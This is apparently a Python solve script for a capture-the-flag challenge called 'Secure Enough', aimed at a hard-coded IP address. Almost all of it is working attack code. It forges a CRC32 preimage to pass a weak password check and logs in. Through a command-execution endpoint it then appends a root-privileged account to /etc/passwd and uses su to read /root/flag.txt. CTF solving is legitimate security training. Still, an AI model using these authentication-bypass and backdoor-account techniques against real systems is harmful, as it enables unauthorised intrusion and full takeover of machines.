#!/usr/bin/env python3
import argparse
import json
import re
import urllib.parse
import zlib

import requests


USERNAME = "danikeo"
PASSWORD_HASH = "7c5e6ea3"
ROOT_PASSWORD = "SecureEnough123!"
ROOT_HASH = "$6$securectf$HrNzmNMbrlTQWoWo5wTEzCtaMtvPFfPZiY2ZZeLI1dfqANes297HlhS3rrEKbjKyhsvQzUlL28OQZ4Kn7NwFp."


def crc32_preimage(target_hex: str, prefix: bytes = b"A" * 10) -> bytes:
    target = int(target_hex, 16)
    base = zlib.crc32(prefix + b"\0\0\0\0") & 0xffffffff
    cols = []
    for bit in range(32):
        suffix = bytearray(4)
        suffix[bit // 8] = 1 << (bit % 8)
        cols.append((zlib.crc32(prefix + bytes(suffix)) & 0xffffffff) ^ base)

    rows = []
    for out_bit in range(32):
        mask = 0
        for var, col in enumerate(cols):
            if (col >> out_bit) & 1:
                mask |= 1 << var
        rows.append([mask, ((target ^ base) >> out_bit) & 1])

    where = [-1] * 32
    row = 0
    for col in range(32):
        pivot = next((i for i in range(row, 32) if (rows[i][0] >> col) & 1), None)
        if pivot is None:
            continue
        rows[row], rows[pivot] = rows[pivot], rows[row]
        where[col] = row
        for i in range(32):
            if i != row and ((rows[i][0] >> col) & 1):
                rows[i][0] ^= rows[row][0]
                rows[i][1] ^= rows[row][1]
        row += 1

    value = 0
    for col, row in enumerate(where):
        if row != -1 and rows[row][1]:
            value |= 1 << col
    suffix = bytes((value >> (8 * i)) & 0xff for i in range(4))
    password = prefix + suffix
    if f"{zlib.crc32(password) & 0xffffffff:08x}" != target_hex:
        raise RuntimeError("CRC32 preimage generation failed")
    return password


def run_command(session: requests.Session, target: str, token: str, cmd: str) -> str:
    response = session.post(
        f"{target}/run",
        headers={"Authorization": f"Bearer {token}"},
        data={"cmd": cmd},
        timeout=20,
    )
    response.raise_for_status()
    return response.text


def main() -> None:
    parser = argparse.ArgumentParser(description="Solve Secure Enough.")
    parser.add_argument("--target", default="http://54.151.159.120:8880")
    args = parser.parse_args()

    target = args.target.rstrip("/")
    password = crc32_preimage(PASSWORD_HASH)
    session = requests.Session()

    login = session.post(
        f"{target}/login",
        headers={"Accept": "application/json", "Content-Type": "application/x-www-form-urlencoded"},
        data=f"username={USERNAME}&password={urllib.parse.quote_from_bytes(password, safe='')}",
        timeout=10,
    )
    login.raise_for_status()
    token = json.loads(login.text)["token"]

    add_root = (
        "grep -q '^ctf2:' /etc/passwd || "
        f"printf 'ctf2:{ROOT_HASH}:0:0:root:/root:/bin/bash\\n' | /usr/bin/tee -a /etc/passwd >/dev/null; "
        f"printf '{ROOT_PASSWORD}\\n' | su ctf2 -c 'cat /root/flag.txt' 2>&1"
    )
    output = run_command(session, target, token, add_root)
    match = re.search(r"MPTC\{[^}\n]+\}", output)
    if match:
        print(f"[+] FLAG: {match.group(0)}")
        return
    raise SystemExit(output)


if __name__ == "__main__":
    main()
